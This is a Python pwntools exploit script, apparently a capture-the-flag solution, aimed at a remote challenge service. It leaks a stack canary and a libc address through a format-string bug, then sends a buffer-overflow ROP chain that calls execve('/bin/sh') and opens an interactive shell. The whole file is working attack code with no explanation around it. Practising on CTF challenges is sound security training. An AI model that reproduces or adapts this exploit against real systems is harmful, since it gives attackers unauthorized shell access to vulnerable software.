from pwn import *

context.arch='amd64'

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'chal.sieberr.live', 21003
r = remote(HOST, PORT)

def find_canary():
    for i in range(100):
        r = remote(HOST, PORT)
        r.sendline(f'%{i+1}$p')
        r.recvuntil('Welcome, ')
        val = r.recvline().strip().decode()
        if len(val) == 18 and val.endswith('00'):
            print(f'Offset {i+1}: {val}')
        r.close()

r.sendline('%47$p %29$p')
r.recvuntil('Welcome, ')

canary, libc_start_call_main_120 = list(map(lambda x: int(x, 16), r.recvline().strip().split()))
libc = libc_start_call_main_120 - 120 - 0x2a500

binsh = libc + 0x1d84ab
pop_rdi = libc + 0x119e9c
pop_rax = libc + 0xe4e97
pop_rsi = libc + 0x11b07d
syscall = libc + 0x288e0

r.sendlineafter('want?\n', '-1')

payload = b'A' * 88 + p64(canary) + b'A' * 8
payload += p64(pop_rax) + p64(0x3b)
payload += p64(pop_rdi) + p64(binsh)
payload += p64(pop_rsi) + p64(0)
payload += p64(syscall)
r.sendline(payload)

r.interactive()